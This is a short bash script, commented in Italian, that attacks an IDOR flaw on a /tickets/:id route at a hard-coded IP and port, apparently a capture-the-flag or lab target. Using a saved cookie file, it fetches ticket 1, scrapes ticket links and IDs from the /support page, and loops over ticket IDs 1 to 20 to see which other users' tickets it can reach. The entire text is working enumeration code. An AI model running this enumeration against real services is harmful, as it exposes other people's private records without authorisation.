#!/bin/bash
# Analizza la rotta /tickets/:id (IDOR). Richiede cookies.txt.
B="${B:-http://154.57.164.78:39263}"
C="cookies.txt"
[[ -f "$C" ]] || { echo "[-] cookies.txt mancante"; exit 1; }

echo "### corpo grezzo di /tickets/1 (i 16 byte) ###"
curl -s -b "$C" "$B/tickets/1"; echo; echo

echo "### tabella 'Open cases' su /support: righe e href dei ticket ###"
curl -s -b "$C" "$B/support" \
  | grep -ioE '/tickets/[^"'"'"' ]+|<tr[^>]*>|<td[^>]*>[^<]*|data-id="[^"]*"|href="[^"]*"' \
  | grep -iE 'tickets/|<td|data-id' | head -40
echo

echo "### enumerazione /tickets/1..20 (status + size) ###"
for i in $(seq 1 20); do
  printf "/tickets/%-3s " "$i"
  curl -s -o /dev/null -w "%{http_code} %{size_download}b\n" -b "$C" "$B/tickets/$i"
done
